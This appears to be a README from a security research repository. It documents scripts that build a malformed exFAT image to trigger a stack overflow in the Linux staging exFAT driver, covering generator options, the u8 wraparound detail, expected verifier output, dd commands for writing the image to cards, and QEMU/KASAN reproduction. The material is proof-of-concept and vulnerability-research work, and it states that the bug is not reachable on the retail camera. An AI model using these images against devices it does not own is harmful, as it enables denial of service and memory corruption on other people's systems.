# `exfat` — malicious-exFAT generator and offline verifier

Tools for the staging exFAT 1.3.0 overflow documented in
[`docs/06-exfat-vulnerability.md`](../../docs/06-exfat-vulnerability.md).

> **Scope.** These scripts build a **denial-of-service probe** for a camera you own, and reproduce the
> bug in QEMU. The image contains no payload and no code. Do not write it to a card that will be used in
> someone else's device.

> **Reachability note (2026-11-30).** On the retail S5M2X the SD card is parsed in ThreadX, not by this
> driver, and the USB path rejects pre-authored filesystems. The generator and verifier remain valid for
> QEMU and for any configuration where Linux mounts the volume, but they are **not** a working camera DoS
> on the retail body. See [`docs/13 §1–2`](../../docs/13-negative-results.md).

## Build an image

```bash
python mkpoc.py --out poc_readdir.img --size-mb 64          # num_ext=254, ~7.6 KB stack write
python mkpoc.py --out poc255.img --num-ext 255              # u8 truncation path (heap primitive)
python mkpoc.py --out probe.img --upcase-size 0             # mount latency probe: reads 4 GiB
python mkpoc.py --out big.img --size-mb 65536 --sparse      # full-size image for a 64 GB card
```

| Option | Default | Meaning |
|---|---|---|
| `--size-mb` | 64 | volume size; must be ≥ the card's real capacity if you write it raw |
| `--cluster-kb` | 32 | cluster size; 1024 directory entries per cluster at 32 KiB |
| `--num-ext` | 254 | file entry `num_ext`; `num_entries = num_ext + 1` in a u8 |
| `--fill` | `0x41` | UTF-16 code unit written into every name entry |
| `--upcase-size` | 512 | 0 ⇒ `((0-1)>>9)+1 = 8,388,608` sectors read at mount |
| `--superfloppy` | off | no MBR; whole image is the volume |
| `--truncate` | off | stop at the last data cluster (small file, not bootable) |
| `--sparse` | off | mark the output sparse on Windows |

## Verify it offline (no kernel, no camera)

```bash
python verify_poc.py poc_readdir.img
```

Expected output for the default image:

```
file entry @root[2]: num_ext=254 -> num_entries(u8)=255
entry_set valid: 1 FILE + 1 STREAM + 253 EXTEND
iterations = num_entries-2 = 253
last byte offset = 7591 (0x1DA7)
caller buffer struct uni_name_t = 516 bytes
==> overflow 7076 bytes (6.91 KiB) past uni_name ...
```

The verifier re-implements `ffsMountVol`, `exfat_mount`, `load_alloc_bitmap`,
`load_upcase_table`, `get_entry_set_in_dir` validation and the copy loop, so a mismatch means the image
would not reach the vulnerable code on a real driver either.

## Writing it to media

| Method | Command | Notes |
|---|---|---|
| raw whole-disk | `dd if=poc_readdir.img of=/dev/sdX bs=1M` (Linux) or Win32DiskImager (Windows) | **check the device path twice** |
| full-size sparse | `--size-mb 65536 --sparse`, then write | needed for the upcase latency probe, which stops at end-of-volume otherwise |
| patch a camera-formatted card | replace a free chain in the root directory with the file/stream/name entries | most compatible; not automated here |

Use a **sacrificial card**. Read-only mounting does not prevent the stack overflow (it is on the read
path), but it does disable the write-path primitives.

## Reproducing in QEMU (recommended first)

1. Build a 4.19 kernel with the staging exFAT driver (`CONFIG_EXFAT_FS=y`) and `CONFIG_KASAN=y`.
   A stock 4.19.124 tree still has the driver at `drivers/staging/exfat/`.
2. `mount -t exfat -o ro,loop poc_readdir.img /mnt` — mounting alone does not trigger it.
3. `ls /mnt` → expect `BUG: KASAN: stack-out-of-bounds in exfat_get_uni_name_from_ext_entry`.

This gives you the report the camera cannot print (`console=null`), and proves the bug independently of
the device.

## What the flags mean

* `0x81` bitmap entry, `0x82` upcase entry, `0x85` file, `0xC0` stream, `0xC1` name.
* `file.num_ext` is one byte; the driver computes `num_entries = num_ext + 1` into a **u8**, so 255 wraps
  to 0 (no copy) — use 254 for the overflow.
* `bpb[0..53)` **must be zero**, otherwise the driver takes the VFAT branch. This is the easiest way to
  build an image that quietly does nothing.
